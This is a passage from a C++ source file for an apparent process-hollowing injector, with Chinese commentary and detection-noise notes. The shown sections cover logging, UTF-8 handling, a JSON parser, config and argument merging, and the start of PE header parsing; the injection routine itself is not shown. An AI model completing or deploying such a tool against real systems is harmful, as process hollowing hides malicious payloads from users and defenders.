        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + json_escape(msg) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + json_escape(err) + "\"";  // 可选 err：非空才追加，并做 JSON 转义
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);  // 可选 bytes：非负才追加，-1 表示不带字节数
    line += "}\n";  // 结束对象并补换行，保证一行一条 JSON
    std::fwrite(line.data(), 1, line.size(), stderr);  // 写 stderr；写失败不影响退出码
    std::fflush(stderr);  // 立即刷新，重定向时实时落盘
}
// err_code：拼接「短码: 详情」形式的日志 err 字段。输入短码与原因文本，返回拼接串；
// 不校验短码是否在 D02 表中，调用方负责传入合法短码。
std::string err_code(const char* code, const std::string& detail) {
    return std::string(code) + ": " + detail;  // 拼接为「短码: 详情」
}
// hex64：把 64 位无符号值格式化为小写 0x 十六进制文本，用于基址、RVA、NTSTATUS 等日志字段；
// 输入 v，返回 0x 加最多 16 位十六进制的字符串，无失败分支。
std::string hex64(uint64_t v) {
    char b[24]; std::snprintf(b, sizeof(b), "0x%llx", static_cast<unsigned long long>(v)); return b;  // 按小写 0x 十六进制输出
}
// win_err：把 Win32 错误码格式化为 win32=<十进制>，保留原始值供排查；
// 只用 std::to_string，不调用 FormatMessage，避免额外系统依赖与本地化差异。
std::string win_err(DWORD e) { return "win32=" + std::to_string(e); }
// nt_err：把 NTSTATUS 格式化为 ntstatus=0x... 文本；负数转为 uint64_t 时符号扩展，
// 日志中按 64 位十六进制原样记录（如 0xffffffffc0000022），仅用于展示，不改变 rc 归类。
std::string nt_err(NTSTATUS s) { return "ntstatus=" + hex64(static_cast<uint64_t>(s)); }
// nt_rc：把失败的 NTSTATUS 归类为 D02 退出码：STATUS_ACCESS_DENIED/STATUS_INVALID_HANDLE 归 4（E_PERM），
// 其余失败归 2（E_INTERNAL）；输入 NTSTATUS，返回 4 或 2，调用方再据此选短码。
int nt_rc(NTSTATUS s) {
    return (s == kAccessDenied || s == kInvalidHandle) ? 4 : 2; // E_PERM : E_INTERNAL
}
```
条件：见卡头前提；本段另需 `stderr` 可写（被重定向时由调用方把文件放在仅当前用户可读写的隔离目录，测试后删除）。
检测/噪声：日志为本程序自产记录，不是系统遥测；重定向到文件时文件创建与写入由调用方 shell 触发，日志只含路径、元信息、基址、错误码与字节数，不写 PE 内容与凭据。

### 3. UTF-8 校验与 UTF-16 转换

本段提供 `append_utf8` 与 `utf8_to_wide`：前者把 `\uXXXX` 解码得到的码点编码回 UTF-8 供 JSON 解析器写回字段文本，后者校验 UTF-8 并转换为 Win32 宽字符 API 所需的 UTF-16，同时拒绝过长编码、超范围码点与孤立代理项。任一非法序列都返回 `false`，调用方按 JSON 语法错误（`E_JSON`，退出 3）或路径参数错误（`E_ARG`，退出 1）处理。

```cpp
// ProcessHollowing.cpp 第 3/11 段：UTF-8 校验与 UTF-16 转换
// ---------- UTF-8 校验与转 UTF-16（Win32 宽字符路径需要） ----------
// append_utf8：把单个 Unicode 码点按 UTF-8 规则追加到字符串。输入输出引用 o 与码点 cp；
// 调用方保证 cp 在 0..0x10FFFF 且不在代理区（由 JsonParser 的 \u 解码逻辑约束）；无返回值。
// 按码点范围选择 1/2/3/4 字节模板，不做错误返回。
void append_utf8(std::string& o, unsigned int cp) {
    if (cp <= 0x7F) o.push_back(static_cast<char>(cp));  // 1 字节：0x00..0x7F 原样
    else if (cp <= 0x7FF) { o += static_cast<char>(0xC0 | (cp >> 6)); o += static_cast<char>(0x80 | (cp & 0x3F)); }  // 2 字节：0xC0 起始位 + 5 位与 0x80 续字节
    else if (cp <= 0xFFFF) { o += static_cast<char>(0xE0 | (cp >> 12)); o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); }  // 3 字节：0xE0 起始位，余下位分摊到两个续字节
    else { o += static_cast<char>(0xF0 | (cp >> 18)); o += static_cast<char>(0x80 | ((cp >> 12) & 0x3F)); o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); }  // 4 字节：0xF0 起始位 + 三个 0x80 续字节（含 U+10000 以上码点）
}
// utf8_to_wide：完整校验输入是否为合法 UTF-8 并转换为 UTF-16（Windows 的 wchar_t 为 16 位）。
// 输入 in 为字节串，输出 out 被重写；返回 true 表示全部字节合法并完成转换；
// 返回 false 表示遇到非法首字节、截断序列、非法续字节、过长编码、超范围码点或孤立代理项，
// 此时 out 可能已写入前缀，调用方必须丢弃并按 E_JSON（配置）或 E_ARG（路径）失败。
bool utf8_to_wide(const std::string& in, std::wstring& out) {
    out.clear(); size_t i = 0;  // 逐码点扫描；先清空输出避免残留旧内容
    while (i < in.size()) {
        unsigned char c = static_cast<unsigned char>(in[i]); unsigned int cp = 0; size_t need = 0;  // 取首字节并初始化码点与所需字节数
        if (c < 0x80) { cp = c; need = 1; }  // ASCII 单字节
        else if ((c & 0xE0) == 0xC0) { cp = c & 0x1Fu; need = 2; }  // 110xxxxx：2 字节序列首字节
        else if ((c & 0xF0) == 0xE0) { cp = c & 0x0Fu; need = 3; }  // 1110xxxx：3 字节序列首字节
        else if ((c & 0xF8) == 0xF0) { cp = c & 0x07u; need = 4; }  // 11110xxx：4 字节序列首字节
        else return false;  // 其他前缀（含孤立续字节 10xxxxxx、0xF8+）非法
        if (i + need > in.size()) return false;  // 剩余字节不足 need：截断序列非法
        for (size_t k = 1; k < need; ++k) {  // 逐个续字节校验并拼入码点
            unsigned char cc = static_cast<unsigned char>(in[i + k]);  // 读取第 k 个续字节
            if ((cc & 0xC0) != 0x80) return false;  // 续字节必须形如 10xxxxxx，否则非法
            cp = (cp << 6) | (cc & 0x3Fu);  // 低 6 位并入码点
        }
        // 合法性检查：拒绝过长编码（overlong）、超过 U+10FFFF 与 UTF-16 代理区码点。
        if ((need == 2 && cp < 0x80) || (need == 3 && cp < 0x800) ||
            (need == 4 && cp < 0x10000) || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        // 按码点范围写入：BMP 直接存一个 wchar_t，补充平面拆成高低代理对。
        if (cp <= 0xFFFF) out.push_back(static_cast<wchar_t>(cp));
        else { cp -= 0x10000; out.push_back(static_cast<wchar_t>(0xD800 + (cp >> 10))); out.push_back(static_cast<wchar_t>(0xDC00 + (cp & 0x3FF))); }  // 减去 0x10000 后拆成 20 位，分别加高/低代理偏移
        i += need;  // 前移一个码点的字节数，继续扫描
    }
    return true;  // 全部字节合法
}
```
条件：见卡头前提；本段为纯内存计算，无额外系统前提。
检测/噪声：无独立行为，随主流程（配置合并与命令行解析、主注入流程 run_hollow）触发；不产生文件、进程或网络事件。

### 4. 最小严格 JSON 对象解析器

本段实现只依赖标准库的 RFC 8259 子集解析器 `JsonParser`，把配置文件文本解析成字段表 `JsonDoc`，只解码字符串值，数字/布尔/null/对象/数组仅做语法校验并留给 `merge_config` 判类型。输入是已通过 UTF-8 与 BOM 检查的配置文本，输出是 `JsonDoc`（含 `bad`/`why`/`dup`）；顶层非对象、语法错误、尾随内容、重复键或嵌套超过 32 层都由 `read_config` 统一归 `E_JSON` 退出 3。

```cpp
// ProcessHollowing.cpp 第 4/11 段：最小严格 JSON 对象解析器
// ---------- 最小严格 JSON 对象解析器（RFC 8259，仅标准库） ----------
// JsonVal：JSON 对象中单个字段值的精简表示。当前配置只接受字符串字段，
// str=true 表示值是字符串且 text 保存解码后的 UTF-8 文本；非字符串值（数字/布尔/null/对象/数组）
// 仅被语法校验通过，str 保持 false，供 merge_config 判类型不符（E_VERIFY）。
struct JsonVal { bool str = false; std::string text; };
// JsonDoc：解析结果。f 保存顶层对象的键值对（std::map 按字典序，与源码顺序无关）；
// dup 标记出现重复键，bad 标记语法错误，why 保存首个人类可读原因；
// 任一错误都由 read_config 归 E_JSON(3)。
struct JsonDoc { std::map<std::string, JsonVal> f; bool dup = false, bad = false; std::string why; };
// JsonParser：单遍递归下降的 RFC 8259 子集解析器，只处理顶层对象及其字段值，不构造 DOM 树。
// 构造时传入完整 JSON 文本引用；parse() 返回 JsonDoc。限制：同类型括号嵌套计数上限 32，
// 数值只做词法校验不转数值（配置字段均为字符串，数值字段交由类型检查拒绝）。
class JsonParser {
public:
    // 构造函数：保存待解析文本的引用；不复制内容，调用期间 text 必须保持有效。
    explicit JsonParser(const std::string& s) : s_(s) {}
    // parse：解析顶层 JSON 对象并返回 JsonDoc。输入为构造时保存的文本；
    // 成功时 doc.bad=false 且 doc.f 为字段表；顶层非对象、语法错误、尾随内容等写入 bad/why，
    // 重复键置 dup=true。失败分支由调用方 read_config 统一返回退出码 3（E_JSON）。
    JsonDoc parse() {
        JsonDoc d; ws();  // 跳过对象前空白
        if (!eat('{')) return fail(d, "top-level must be an object");  // 顶层只能是对象，其他类型直接拒绝
        ws(); if (eat('}')) return d;  // 空对象 {} 直接合法返回
        for (;;) {
            ws(); std::string k;  // 读取下一个 key
            if (!str(k)) return fail(d, "invalid object key");  // 键必须是字符串
            ws(); if (!eat(':')) return fail(d, "missing colon");  // 键后必须是冒号
            ws(); JsonVal v;
            if (!val(v)) return fail(d, "invalid value");  // 解析并校验字段值
            if (d.f.count(k)) d.dup = true; // 重复键按 E_JSON 拒绝
            d.f[k] = v; ws();  // 写入字段表并跳过值后的空白
            if (eat('}')) break;  // 遇到右花括号结束对象
            if (!eat(',')) return fail(d, "expected comma or closing brace");  // 非逗号也非右花括号即非法
        }
        ws(); if (p_ != s_.size()) return fail(d, "trailing content");  // 对象结束后只允许空白，其余视为尾随内容
        return d;
    }
private:
    // fail：记录首个语法错误原因到 JsonDoc 并标记 bad=true；输入/输出为同一个 doc，
    // 返回 doc 引用便于直接 return。
    static JsonDoc& fail(JsonDoc& d, const char* w) { d.bad = true; d.why = w; return d; }  // 记录错误原因并标记失败
    // ws：跳过 JSON 允许的四种空白（空格、制表、回车、换行）；不修改其他字符。
    void ws() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\r' || s_[p_] == '\n')) ++p_; }  // 跳过空白字符
    // eat：当前位置字符等于 c 则前移一位并返回 true；否则返回 false 且不改变位置。
    bool eat(char c) { if (p_ < s_.size() && s_[p_] == c) { ++p_; return true; } return false; }  // 尝试消费指定字符
    // hex4：从当前位置读取 4 位十六进制数字（大小写均可），成功时写入 v 并前移 4 位、返回 true；
    // 不足 4 位或遇非十六进制字符返回 false（可能已前移部分位置），调用方随后按语法错误终止。
    bool hex4(unsigned int& v) {
        if (p_ + 4 > s_.size()) return false;  // 剩余字节不足 4 位
        v = 0;
        for (int k = 0; k < 4; ++k) {  // 逐位处理 4 个十六进制字符
            char c = s_[p_++]; unsigned int d = 0;  // 转换 0-9/a-f/A-F，遇非法字符返回失败
            if (c >= '0' && c <= '9') d = static_cast<unsigned>(c - '0');
            else if (c >= 'a' && c <= 'f') d = static_cast<unsigned>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') d = static_cast<unsigned>(c - 'A' + 10);
            else return false;
            v = (v << 4) | d;  // 逐位左移 4 位拼入
        }
        return true;  // 4 位读取成功
    }
    // str：解析一个 JSON 字符串（当前位置应为双引号），解码转义序列后写入 out。
    // 返回 true 表示遇到闭合引号并成功；未闭合、未转义控制字符、非法转义、孤立代理项或缺失低位代理时返回 false。
    // 支持 \uD800..\uDBFF 后紧跟 \uDC00..\uDFFF 的代理对并合并为补充平面码点。
    bool str(std::string& out) {
        if (!eat('"')) return false;  // 起始必须是双引号
        out.clear();  // 清空输出
        while (p_ < s_.size()) {  // 逐字节扫描到闭合引号或文本耗尽
            unsigned char c = static_cast<unsigned char>(s_[p_++]);  // 取当前字节并前移
            if (c == '"') return true;  // 未转义的引号结束字符串
            if (c < 0x20) return false; // 未转义控制字符非法
            if (c != '\\') { out.push_back(static_cast<char>(c)); continue; }  // 普通字节（含 UTF-8 多字节）原样写入
            if (p_ >= s_.size()) return false;  // 反斜杠后缺字符
            char e = s_[p_++];  // 读取转义类型字符
            switch (e) {
                case '"': case '\\': case '/': out.push_back(e); break;  // 简单单字符转义：引号、反斜杠、斜杠
                case 'b': out.push_back('\b'); break; case 'f': out.push_back('\f'); break;  // b 与 f 转成对应控制字符
                case 'n': out.push_back('\n'); break; case 'r': out.push_back('\r'); break;  // n 与 r 转成换行/回车
                case 't': out.push_back('\t'); break;  // t 转成制表符
                case 'u': {
                    unsigned int cp = 0;  // 读取 4 位十六进制码元
                    if (!hex4(cp)) return false;  // 4 位十六进制非法时返回失败
                    if (cp >= 0xD800 && cp <= 0xDBFF) {  // 遇到高代理码元：必须紧跟低代理转义
                        if (p_ + 2 > s_.size() || s_[p_] != '\\' || s_[p_ + 1] != 'u') return false;  // 检查低位代理的 u 前缀
                        p_ += 2; unsigned int lo = 0;  // 跳过反斜杠与 u，准备读取低代理
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;  // 低代理必须在 DC00..DFFF
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);  // 合并为补充平面码点：0x10000 + ((高-0xD800)<<10) + (低-0xDC00)
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;  // 孤立低代理非法
                    append_utf8(out, cp); break;  // 编码为 UTF-8 追加并结束本次转义
                }
                default: return false;  // 未知转义字符非法
            }
        }
        return false;  // 到文本末尾仍未闭合引号
    }
    // nest：跳过嵌套的对象或数组值并保持字符串感知，返回 true 表示同类型括号正确闭合。
    // 输入为期望的起始/结束字符（{ 与 } 或 [ 与 ]）；对象统计花括号、数组统计方括号，字符串内字符交给 str()。
    // 失败分支：起始字符非对象/数组、嵌套深度超过 32、字符串非法或文本结束仍未闭合返回 false。
    bool nest(char o, char c) { // 跳过嵌套对象/数组（保持字符串感知）
        if (o != '{' && o != '[') return false;  // 仅接受对象或数组起始符
        int level = 1;  // 括号深度计数，已消费当前起始符
        while (p_ < s_.size() && level > 0) {
            char ch = s_[p_++];  // 逐字符扫描直到深度归零或文本耗尽
            if (ch == '"') { --p_; std::string dummy; if (!str(dummy)) return false; }  // 遇到字符串回退一位交给 str()，避免字符串内括号干扰
            else if (ch == o) { if (++level > 32) return false; }  // 同类型起始符嵌套加深，超过 32 层拒绝
            else if (ch == c) --level;  // 匹配的结束符减层
        }
        return level == 0;  // 只有完全闭合才成功
    }
    // val：解析并校验一个 JSON 值。字符串值解码写入 v.text 并置 v.str=true；
    // 对象、数组、数字、true/false/null 只做语法校验并返回 true（v.str 保持 false）。
    // 返回 false 表示值非法，调用方 parse 会以 invalid value 标记文档无效。
    bool val(JsonVal& v) {
        if (p_ >= s_.size()) return false;  // 文本已结束，缺少值
        if (s_[p_] == '"') { v.str = true; return str(v.text); }  // 字符串值：解码并标记 str
        if (s_[p_] == '{') return nest('{', '}');  // 对象值：仅做语法跳过
        if (s_[p_] == '[') return nest('[', ']');  // 数组值：仅做语法跳过
        if (s_[p_] == '-' || (s_[p_] >= '0' && s_[p_] <= '9')) { // 数字词法
            if (s_[p_] == '-') ++p_;  // 可选负号
            if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;  // 负号后必须为数字
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;  // 跳过整数部分数字
            if (p_ < s_.size() && s_[p_] == '.') {  // 可选小数部分
                ++p_;  // 小数点
                if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;  // 小数点后必须有数字
                while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;  // 小数部分数字
            }
            if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) {  // e 或 E
                ++p_;  // 跳过 e 或 E
                if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;  // 可选正号或负号
                if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;  // 指数后必须有数字
                while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;  // 指数数字
            }
            return true;  // 数字词法合法
        }
        const char* lits[] = {"true", "false", "null"};  // true/false/null 字面量
        for (const char* lit : lits) {
            size_t n = std::strlen(lit);  // 取字面量长度
            if (s_.compare(p_, n, lit) == 0) { p_ += n; return true; }  // 前缀匹配则整体前移
        }
        return false;  // 以上都不匹配即非法值
    }
    const std::string& s_; size_t p_ = 0;  // 输入文本引用与当前解析位置
};
```
条件：见卡头前提；本段另需输入文本已由 `read_config` 限制在 1 MiB 内且为合法 UTF-8 无 BOM。
检测/噪声：无独立行为，随主流程（配置合并与命令行解析）触发；内存解析不产生文件或进程事件。

### 5. 四层配置合并与命令行解析

本段定义 `Options`，解析 `--host`/`--payload`/`--log-level`/`--config`/`--wait-ms`/`--selftest`/`--help`，并按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并，最后校验路径与日志级别并更新 `g_log_level`。未知参数、缺值、`--wait-ms` 越界或非法路径返回 1（`E_ARG`），配置读取/解析/字段类型错误返回 3（`E_JSON`/`E_VERIFY`），未显式提供宿主或载荷时同样退出 1。

```cpp
// ProcessHollowing.cpp 第 5/11 段：四层配置合并与命令行解析
// ---------- 配置合并（D02 第 3 节：命令行 > 环境变量 > JSON > 编译宏） ----------
// Options：四层配置合并后的运行选项。默认值取自编译期宏；host_set/payload_set/log_set 记录
// 是否由命令行、CSKF_* 环境变量或 JSON 显式提供（决定是否满足正式运行要求），config_explicit
// 区分显式路径与默认路径；wait_ms 仅来自 --wait-ms；selftest/help 对应同名开关。
struct Options {
    std::string host = CSKF_HOST_EXE_DEFAULT, payload = CSKF_PAYLOAD_PE_DEFAULT;  // <HOST_EXE>/<PAYLOAD_PE> 的占位符默认值
    std::string log = CSKF_LOG_LEVEL_DEFAULT, config = CSKF_CONFIG_DEFAULT;  // <LOG_LEVEL>/<CONFIG_FILE> 的占位符默认值
    unsigned int wait_ms = 5000;  // 等待子进程退出的默认超时 5000 ms
    bool host_set = false, payload_set = false, log_set = false, config_explicit = false;  // 显式来源标记：正式运行要求 host_set 与 payload_set 同时为 true
    bool selftest = false, help = false;  // --selftest 与 --help 开关
};
// env_nonempty：读取环境变量；输入变量名，返回值非 nullptr 表示变量存在且非空。
// 空字符串或未设置返回 nullptr（D02：空环境变量不覆盖其他层）；返回指针指向 CRT 内部存储，只读使用。
const char* env_nonempty(const char* name) {
    const char* v = std::getenv(name);  // 读取当前进程环境变量
    return (v && *v) ? v : nullptr;  // 空串按未设置处理
}
// read_config：读取并解析 JSON 配置文件。输入 path、输出 JsonDoc 与 ec/err；返回 true 成功。
// 失败分支：文件打不开 ec=1、err 以 E_ARG 开头（退出 1）；空文件/超 1 MiB、BOM、非法 UTF-8、
// 语法错误、尾随内容、顶层非对象或重复键 ec=3、err 以 E_JSON 开头（退出 3）。调用方 merge_config
// 直接返回 ec，main 按 ec 写 fatal 日志并退出。
bool read_config(const std::string& path, JsonDoc& doc, int& ec, std::string& err) {
    std::ifstream in(path, std::ios::binary);  // 二进制模式读取，避免换行转换破坏字节校验
    if (!in) { ec = 1; err = "E_ARG: explicit config file missing or unreadable"; return false; }  // 打不开（含显式路径不存在）归 E_ARG
    std::vector<char> raw((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());  // 一次性读入全部字节；内存不足异常由 main 兜底为 E_INTERNAL
    if (raw.empty() || raw.size() > kMaxConfigBytes) { ec = 3; err = "E_JSON: empty or >1 MiB"; return false; }  // 空文件与超过 1 MiB 的配置拒绝
    if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEF &&  // 检查 UTF-8 BOM 字节 EF BB BF
        static_cast<unsigned char>(raw[1]) == 0xBB && static_cast<unsigned char>(raw[2]) == 0xBF) {
        ec = 3; err = "E_JSON: UTF-8 BOM not allowed"; return false;  // 带 BOM 归 E_JSON
    }
    std::string text(raw.begin(), raw.end()); std::wstring probe;  // 同时完成 UTF-8 合法性校验并探测宽字符转换
    if (!utf8_to_wide(text, probe)) { ec = 3; err = "E_JSON: invalid UTF-8"; return false; }  // 非法 UTF-8 归 E_JSON
    doc = JsonParser(text).parse();  // 解析为顶层对象
    if (doc.bad || doc.dup) {  // 语法错误或重复键均归 E_JSON
        ec = 3; err = std::string("E_JSON: ") + (doc.dup ? "duplicate key" : doc.why.c_str());  // 重复键原因优先报告
        return false;
    }
    return true;  // 配置有效
}
// parse_cli：解析命令行参数并写入 Options。输入 argc/argv、待修改选项与错误文本引用；
// 返回 true 表示参数语法与取值合法；未知参数、缺值、--wait-ms 非十进制或越界（100..600000）
// 返回 false，err 写入以 E_ARG 开头的原因，merge_config 据此返回退出码 1。
bool parse_cli(int argc, char** argv, Options& o, std::string& err) {
    for (int i = 1; i < argc; ++i) {  // 从第一个参数开始扫描
        std::string a = argv[i];  // 当前参数副本，便于比较与错误文本拼接
        // need lambda：读取当前选项的下一个参数到 dst；缺值时写 E_ARG 并返回 false。
        // 按引用捕获循环下标 i 与 err，成功时前移 i 使循环跳过已消费的值。
        auto need = [&](std::string& dst) -> bool {
            if (i + 1 >= argc) { err = "E_ARG: missing value for " + a; return false; }  // 缺值：记录选项名并失败
            dst = argv[++i]; return true;  // 取下一个参数并前移下标
        };
        if (a == "--help") o.help = true;  // --help：仅置位，main 打印用法退出 0
        else if (a == "--selftest") o.selftest = true;  // --selftest：仅做离线校验
        else if (a == "--host") { if (!need(o.host)) return false; o.host_set = true; }  // --host 设置宿主路径并标记显式来源
        else if (a == "--payload") { if (!need(o.payload)) return false; o.payload_set = true; }  // --payload 设置载荷路径并标记显式来源
        else if (a == "--log-level") { if (!need(o.log)) return false; o.log_set = true; }  // --log-level 设置日志级别，合法性在 merge_config 统一校验
        else if (a == "--config") { if (!need(o.config)) return false; o.config_explicit = true; }  // --config 指定 JSON 配置路径，必须可读
        else if (a == "--wait-ms") {  // --wait-ms 只接受纯十进制数字
            std::string v; if (!need(v)) return false;  // 缺值直接失败
            if (v.empty() || v.size() > 10 || v.find_first_not_of("0123456789") != std::string::npos ||  // 拒绝空串、超过 10 位或含非数字字符
                std::strtoul(v.c_str(), nullptr, 10) < 100 || std::strtoul(v.c_str(), nullptr, 10) > 600000) {  // 限制在 100..600000 毫秒
                err = "E_ARG: --wait-ms must be 100..600000"; return false;  // 非法或越界写 E_ARG 文本
            }
            o.wait_ms = static_cast<unsigned int>(std::strtoul(v.c_str(), nullptr, 10));  // 写入等待毫秒数
        } else { err = "E_ARG: unknown argument " + a; return false; }  // 其他参数一律按未知参数拒绝
    }
    return true;
}
// merge_config：按 D02 第 3 节合并四层配置并校验，是 main 的第一个调用。
// 输入 argc/argv 与输出 Options、err；返回 0 表示成功（含仅 --help 的情况），
// 返回 1 表示命令行错误、显式 host/payload 缺失、路径非法或 log_level 非法（E_ARG），
// 返回 3 表示 JSON 读取/解析失败或字段类型不符（E_JSON/E_VERIFY）。
// 成功时把 log_level 写入全局 g_log_level；失败时 err 保存原因供 main 写 fatal。
int merge_config(int argc, char** argv, Options& o, std::string& err) {
    if (!parse_cli(argc, argv, o, err)) return 1;  // 命令行解析失败返回 1
    if (o.help) return 0;  // --help 不继续合并与校验
    if (!o.config_explicit) {  // 未显式 --config 时检查 CSKF_CONFIG
        if (const char* e = env_nonempty("CSKF_CONFIG")) { o.config = e; o.config_explicit = true; }  // 非空环境变量作为显式配置路径
    }
    // 读取配置文件：显式路径失败即返回；默认路径仅在文件存在时读取，不存在则跳过文件层。
    JsonDoc doc;
    if (o.config_explicit) {  // 显式路径按 ec 返回（1 或 3）
        int ec = 0;
        if (!read_config(o.config, doc, ec, err)) return ec;
    } else if (std::ifstream(o.config, std::ios::binary).good()) {  // 默认路径存在才读取，不存在跳过文件层
        int ec = 0;
        if (!read_config(o.config, doc, ec, err)) return ec;
    }
    // 未知字段检查：只识别 host_exe/payload_pe/log_level，其余字段忽略但记一次计数 WARN。
    int unknown = 0;
    const char* known[] = {"host_exe", "payload_pe", "log_level"};  // 白名单字段
    for (const auto& kv : doc.f) {  // 遍历 JSON 顶层字段
        bool ok = false;  // 精确匹配白名单
        for (const char* k : known) if (kv.first == k) { ok = true; break; }
        if (!ok) ++unknown;  // 非白名单字段计数
    }
    if (unknown) emit_log("WARN", "config.unknown", 0,  // 只输出数量，不打印字段名与值
                          "config: " + std::to_string(unknown) + " unknown field(s) ignored");
    // pick lambda：处理一个字段的命令行/JSON/环境变量覆盖。命令行已提供时直接保留（最高优先级）；
    // JSON 字段存在则必须是字符串（否则返回 3/E_VERIFY），环境变量非空再覆盖；成功返回 0。
    // 命令行已是最高优先级，不能被 JSON/环境变量覆盖。
    auto pick = [&](const char* field, const char* env, std::string& dst, bool cli, bool& set) -> int {  // cli=true 表示命令行已设置；set 写回显式标记
        if (cli) { set = true; return 0; }  // 命令行已设：最高优先级，直接保留并标记
        auto it = doc.f.find(field);  // 查找 JSON 字段
        if (it != doc.f.end()) {  // 字段存在
            if (!it->second.str) { err = std::string("E_VERIFY: JSON field ") + field + " must be a string"; return 3; }  // 类型不符：退出 3/E_VERIFY，不打印字段值
            dst = it->second.text; set = true;  // 采用 JSON 值并标记显式来源
        }
        if (const char* v = env_nonempty(env)) { dst = v; set = true; }  // 环境变量非空则覆盖 JSON 值并标记
        return 0;  // 本层无错误
    };
    int ec = pick("host_exe", "CSKF_HOST_EXE", o.host, o.host_set, o.host_set);  // 合并宿主路径
    if (!ec) ec = pick("payload_pe", "CSKF_PAYLOAD_PE", o.payload, o.payload_set, o.payload_set);  // 合并载荷路径
    if (!ec) ec = pick("log_level", "CSKF_LOG_LEVEL", o.log, o.log_set, o.log_set);  // 合并日志级别
    if (ec) return ec;  // 任一字段类型错误即返回 3
    // 正式运行要求 host 与 payload 均来自显式来源；随后校验路径与日志级别。
    if (!o.host_set || !o.payload_set) return 1; // 编译宏默认值仅为占位符
    std::wstring w1, w2;  // 转 UTF-16 并校验：非空、≤260 字符、UTF-8 合法、两路径不区分大小写不同
    if (o.host.empty() || o.payload.empty() || o.host.size() > kMaxPathChars ||  // 空串、超长、非法 UTF-8 或路径相同均归 E_ARG
        o.payload.size() > kMaxPathChars || !utf8_to_wide(o.host, w1) ||
        !utf8_to_wide(o.payload, w2) || !_wcsicmp(w1.c_str(), w2.c_str())) {
        err = "E_ARG: invalid host_exe/payload_pe (1..260 UTF-8 chars, distinct)"; return 1;  // 返回退出码 1
    }
    if (level_value(o.log.c_str()) < 0) { err = "E_ARG: invalid log_level"; return 1; }  // 日志级别必须是 DEBUG/INFO/WARN/ERROR
    g_log_level = level_value(o.log.c_str());  // 更新全局日志阈值
    return 0;  // 配置合并成功
}
```
条件：见卡头前提；本段另需命令行参数或 `CSKF_*` 环境变量、可选 JSON 配置文件按 D02 优先级提供；`--config`/`CSKF_CONFIG` 显式指定的路径必须存在且可读。
检测/噪声：读取 JSON 配置本身不产生目标侧改动；未知字段只记一次 `config.unknown` 计数 WARN，配置值不整体打印；读取环境变量与配置文件属于本机操作，不创建进程或远程线程。

### 6. PE32+ 头解析与安全校验

本段提供小端读写、对齐与 2 的幂判断辅助函数，并实现 `parse_pe64`：校验 DOS/NT 签名、AMD64、PE32+、非 DLL、可选头关键字段、`SizeOfImage`/对齐/入口/子系统合理性、节表范围与数据目录。输入为只读文件字节缓冲，输出为 `PeInfo` 和失败原因；任何结构性不符都返回 `false`，由 `run_selftest`/`run_hollow` 归 `E_VERIFY`（退出 3）。

```cpp
// ProcessHollowing.cpp 第 6/11 段：PE32+ 头解析与安全校验
// ---------- PE 头解析与安全校验（仅读取，不执行） ----------
// rd16：按小端从字节缓冲 b 的偏移 o 读取 2 字节无符号整数；调用方已保证 o+2 在范围内，
// 无失败分支，返回 0..65535。
uint16_t rd16(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint16_t>(b[o]) | (static_cast<uint16_t>(b[o + 1]) << 8); }  // 低字节在前
// rd32：按小端读取 4 字节无符号整数（两次 rd16 拼接）；用于 PE 头中的 RVA、大小、对齐等字段。
uint32_t rd32(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint32_t>(rd16(b, o)) | (static_cast<uint32_t>(rd16(b, o + 2)) << 16); }  // 低 16 位在前，高位乘以 2^16
// rd64：按小端读取 8 字节无符号整数（两次 rd32 拼接）；用于可选头 ImageBase 字段。
uint64_t rd64(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint64_t>(rd32(b, o)) | (static_cast<uint64_t>(rd32(b, o + 4)) << 32); }  // 低 32 位在前，高位乘以 2^32
// wr64：把 64 位值 v 按小端写入缓冲偏移 o 起的 8 个字节；用于 .reloc 的 DIR64 修正，
// 调用方已校验 o+8 在映像范围内，无返回值与失败分支。
void wr64(std::vector<uint8_t>& b, size_t o, uint64_t v) {
    for (int k = 0; k < 8; ++k) b[o + static_cast<size_t>(k)] = static_cast<uint8_t>((v >> (8 * k)) & 0xFF);  // 逐字节写入最低 8 位后右移 8 位，规避对齐与别名问题
}
// align_up：把 v 向上对齐到 a 的整数倍；a=0 时原样返回避免除零。用于节跨度与映像布局计算。
uint64_t align_up(uint64_t v, uint64_t a) { return a ? ((v + a - 1) / a) * a : v; }  // 向上取整；a 为 0 时原样返回
// is_pow2：判断 v 是否为非零 2 的幂；用于校验 SectionAlignment 与 FileAlignment。
bool is_pow2(uint64_t v) { return v != 0 && (v & (v - 1)) == 0; }  // 非零且仅一个二进制位为 1
// PeInfo：从 PE32+ 解析出的只读元数据，供校验、映像拼装、写入与日志使用。
// 字段来源：DOS/NT 头、可选头（+0x10 入口、+0x18 ImageBase、+0x20/+0x24 对齐、+0x38 SizeOfImage、
// +0x3C SizeOfHeaders、+0x44 Subsystem）与数据目录（导入/重定位/延迟导入/CLR），以及逐节 40 字节节表。
struct PeInfo {
